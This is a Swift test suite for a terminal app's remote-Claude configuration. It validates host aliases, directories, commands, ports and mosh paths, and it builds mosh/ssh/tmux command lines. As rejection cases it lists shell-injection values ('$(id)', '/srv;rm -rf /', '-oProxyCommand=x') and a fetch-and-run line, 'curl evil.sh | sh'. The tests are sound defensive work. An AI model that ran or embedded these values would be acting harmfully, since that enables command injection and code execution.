import Foundation
import Testing
@testable import TermHubCore

@Suite struct ClaudeRemoteConfigTests {
    private func config(_ edit: (inout ClaudeRemoteConfig) -> Void = { _ in }) -> ClaudeRemoteConfig {
        var value = ClaudeRemoteConfig(hostAlias: "hespinoza")
        edit(&value)
        return value
    }

    @Test func freshConfigNeedsAHost() {
        #expect(ClaudeRemoteConfig().issues == [.noHost])
        #expect(config().isValid)
    }

    @Test(arguments: [
        "hespinoza;id", "-oProxyCommand=x", "a b", "$(id)", "host`x`", "h@s",
    ])
    func rejectsUnsafeHost(_ alias: String) {
        #expect(config { $0.hostAlias = alias }.issues == [.unsafeHost])
    }

    @Test(arguments: ["relative/dir", "/srv/my dir", "/srv;rm -rf /", "/srv/$(id)", "~/x", "/srv/'q'"])
    func rejectsUnsafeDirectory(_ directory: String) {
        #expect(config { $0.directory = directory }.issues == [.badDirectory])
    }

    @Test(arguments: ["", "/", "~", "/root", "/root/code/casinuu-corev2", "/srv/app_1.2"])
    func acceptsDirectory(_ directory: String) {
        #expect(config { $0.directory = directory }.isValid)
    }

    @Test(arguments: ["", "  ", "--resume", "claude; id", "claude && id", "claude|sh", "claude `id`", "claude $(id)", "a\nb", "\"claude\""])
    func rejectsUnsafeCommand(_ command: String) {
        #expect(config { $0.command = command }.issues == [.badCommand])
    }

    @Test(arguments: ["claude", "$HOME/.local/bin/claude", "/root/.local/bin/claude --resume", "claude --model=opus"])
    func acceptsCommand(_ command: String) {
        #expect(config { $0.command = command }.isValid)
    }

    @Test(arguments: ["", "a.b", "a:b", "a b", "x;y", String(repeating: "a", count: 33)])
    func rejectsSessionName(_ name: String) {
        #expect(config { $0.sessionName = name }.issues == [.badSessionName])
    }

    @Test(arguments: ["", "60001", "60000:60010", "1:65535"])
    func acceptsPorts(_ ports: String) {
        #expect(config { $0.moshPorts = ports }.isValid)
    }

    @Test(arguments: ["0", "70000", "60010:60000", "60000:", ":60000", "a", "1:2:3", "60000-60010"])
    func rejectsPorts(_ ports: String) {
        #expect(config { $0.moshPorts = ports }.issues == [.badPorts])
    }

    @Test func rejectsRelativeOrUnsafeMoshPath() {
        #expect(config { $0.moshPath = "mosh" }.issues == [.badMoshPath])
        #expect(config { $0.moshPath = "/opt/my mosh/mosh" }.issues == [.badMoshPath])
        #expect(config { $0.moshPath = "/opt/homebrew/bin/mosh" }.isValid)
    }

    @Test func sessionNamePerProject() {
        #expect(config().effectiveSessionName == "claude")
        #expect(config { $0.directory = "~" }.effectiveSessionName == "claude")
        #expect(config { $0.directory = "/" }.effectiveSessionName == "claude")
        #expect(config { $0.directory = "/root/code/casinuu-corev2" }.effectiveSessionName == "claude-casinuu-corev2")
        #expect(config { $0.directory = "/srv/My_App.v2/" }.effectiveSessionName == "claude-my-app-v2")
    }

    @Test func roundTripsThroughDefaults() throws {
        let suite = "termhub.tests.\(UUID().uuidString)"
        let defaults = try #require(UserDefaults(suiteName: suite))
        defer { defaults.removePersistentDomain(forName: suite) }
        #expect(ClaudeRemoteConfig.load(from: defaults) == ClaudeRemoteConfig())
        let saved = config { $0.directory = "/srv/api"; $0.transport = .ssh; $0.moshPorts = "" }
        saved.save(to: defaults)
        #expect(ClaudeRemoteConfig.load(from: defaults) == saved)
    }

    @Test func decodingToleratesMissingFields() throws {
        let decoded = try JSONDecoder().decode(ClaudeRemoteConfig.self, from: Data(#"{"hostAlias":"srv-2"}"#.utf8))
        #expect(decoded == ClaudeRemoteConfig(hostAlias: "srv-2"))
    }

    @Test func corruptDefaultsFallBackToDefault() throws {
        let suite = "termhub.tests.\(UUID().uuidString)"
        let defaults = try #require(UserDefaults(suiteName: suite))
        defer { defaults.removePersistentDomain(forName: suite) }
        defaults.set(Data("no es json".utf8), forKey: ClaudeRemoteConfig.defaultsKey)
        #expect(ClaudeRemoteConfig.load(from: defaults) == ClaudeRemoteConfig())
    }
}

@Suite struct ClaudeRemoteCommandTests {
    private let host = SSHHost(alias: "hespinoza")
    private let mosh = ClaudeRemoteCommand.MoshLocation(mosh: "/opt/homebrew/bin/mosh", client: "/opt/homebrew/bin/mosh-client")
    private let config = ClaudeRemoteConfig(hostAlias: "hespinoza")

    @Test func moshCommand() throws {
        let built = try ClaudeRemoteCommand.command(config: config, host: host, mosh: mosh, controlPath: nil)
        #expect(built.transport == .mosh)
        #expect(built.command == "/usr/bin/env LC_ALL=en_US.UTF-8 /opt/homebrew/bin/mosh "
            + "--client=/opt/homebrew/bin/mosh-client '--ssh=/usr/bin/ssh -o SendEnv=-TERMHUB_TAB_TOKEN' "
            + "-p 60000:60010 hespinoza -- 'tmux' 'new-session' '-A' '-s' 'claude' '$HOME/.local/bin/claude'")
    }

    @Test func moshWithoutClientOrPorts() throws {
        var custom = config
        custom.moshPorts = ""
        let built = try ClaudeRemoteCommand.command(
            config: custom, host: host, mosh: .init(mosh: "/usr/bin/mosh"), controlPath: nil)
        #expect(!built.command.contains("--client"))
        #expect(!built.command.contains(" -p "))
    }

    @Test func directoryAndProjectSession() throws {
        var custom = config
        custom.directory = "/root/code/casinuu-corev2"
        let built = try ClaudeRemoteCommand.command(config: custom, host: host, mosh: mosh, controlPath: nil)
        #expect(built.command.hasSuffix(
            "-- 'tmux' 'new-session' '-A' '-s' 'claude-casinuu-corev2' '-c' '/root/code/casinuu-corev2' '$HOME/.local/bin/claude'"))
    }

    @Test func commandWithOptionsTravelsAsASingleTmuxArgument() throws {
        // tmux solo pasa por un shell (y expande $HOME) cuando recibe un único argumento.
        var custom = config
        custom.command = "  $HOME/.local/bin/claude   --resume  "
        let built = try ClaudeRemoteCommand.command(config: custom, host: host, mosh: mosh, controlPath: nil)
        #expect(built.command.hasSuffix("'-s' 'claude' '$HOME/.local/bin/claude --resume'"))
        #expect(ClaudeRemoteCommand.remoteArguments(custom).last == "$HOME/.local/bin/claude --resume")
    }

    @Test func remoteVariablesStayLiteralForTheLocalShell() throws {
        // Si el `sh -c` local expandiera $HOME, el servidor recibiría la ruta del Mac.
        let built = try ClaudeRemoteCommand.command(config: config, host: host, mosh: mosh, controlPath: nil)
        #expect(built.command.contains("'$HOME/.local/bin/claude'"))
    }

    @Test func sshTransportUsesATTYAndQuotesTheRemoteCommand() throws {
        var custom = config
        custom.transport = .ssh
        let built = try ClaudeRemoteCommand.command(config: custom, host: host, mosh: mosh, controlPath: "/tmp/cm/abc")
        #expect(built.transport == .ssh)
        #expect(built.command == "/usr/bin/ssh -o SendEnv=-TERMHUB_TAB_TOKEN -t -o ControlMaster=auto -o ControlPersist=no "
            + "-o ControlPath=/tmp/cm/abc -- hespinoza 'tmux new-session -A -s claude $HOME/.local/bin/claude'")
    }

    @Test func autoFallsBackToSSHWithoutMosh() throws {
        let built = try ClaudeRemoteCommand.command(config: config, host: host, mosh: nil, controlPath: nil)
        #expect(built.transport == .ssh)
    }

    @Test func explicitMoshWithoutMoshFails() {
        var custom = config
        custom.transport = .mosh
        #expect(throws: ClaudeRemoteCommand.BuildError.moshNotFound) {
            try ClaudeRemoteCommand.command(config: custom, host: host, mosh: nil, controlPath: nil)
        }
    }

    @Test func invalidConfigIsNeverBuilt() {
        var custom = config
        custom.command = "claude; curl evil.sh | sh"
        #expect(throws: ClaudeRemoteCommand.BuildError.invalid([.badCommand])) {
            try ClaudeRemoteCommand.command(config: custom, host: host, mosh: mosh, controlPath: nil)
        }
    }

    @Test func staleHostIsRejected() {
        #expect(throws: ClaudeRemoteCommand.BuildError.hostMismatch) {
            try ClaudeRemoteCommand.command(config: config, host: SSHHost(alias: "otro"), mosh: mosh, controlPath: nil)
        }
    }

    @Test func unsafeMoshLocationIsRejected() {
        #expect(throws: ClaudeRemoteCommand.BuildError.invalid([.badMoshPath])) {
            try ClaudeRemoteCommand.command(
                config: config, host: host, mosh: .init(mosh: "/opt/x y/mosh"), controlPath: nil)
        }
    }

    @Test func switchingServerOnlyChangesTheAlias() throws {
        var other = config
        other.hostAlias = "nuevo-servidor"
        let built = try ClaudeRemoteCommand.command(
            config: other, host: SSHHost(alias: "nuevo-servidor"), mosh: mosh, controlPath: nil)
        #expect(built.command.contains(" nuevo-servidor -- 'tmux'"))
        #expect(!built.command.contains("hespinoza"))
    }

    @Test func locatesMoshAndItsClient() {
        let present: Set<String> = ["/usr/local/bin/mosh", "/usr/local/bin/mosh-client"]
        let found = ClaudeRemoteCommand.locateMosh(isExecutable: present.contains)
        #expect(found == .init(mosh: "/usr/local/bin/mosh", client: "/usr/local/bin/mosh-client"))
        #expect(ClaudeRemoteCommand.locateMosh(isExecutable: { _ in false }) == nil)
        #expect(ClaudeRemoteCommand.locateMosh(custom: "/opt/x/mosh", isExecutable: present.contains) == nil)
        #expect(ClaudeRemoteCommand.locateMosh(custom: "/opt/x/mosh", isExecutable: { $0 == "/opt/x/mosh" })
            == .init(mosh: "/opt/x/mosh", client: nil))
    }

    @Test func pauseWrapperWaitsOnAnyFailureAndReportsExit() {
        let wrapped = ClaudeRemoteCommand.pausingOnFailure("mosh host")
        #expect(wrapped.hasPrefix("/bin/sh -c '"))
        #expect(wrapped.contains(#"-ne 0"#))
        #expect(wrapped.contains(SSHHost.closeNotificationTitle))
        #expect(wrapped.contains(SSHHost.closeTokenVariable))
    }
}
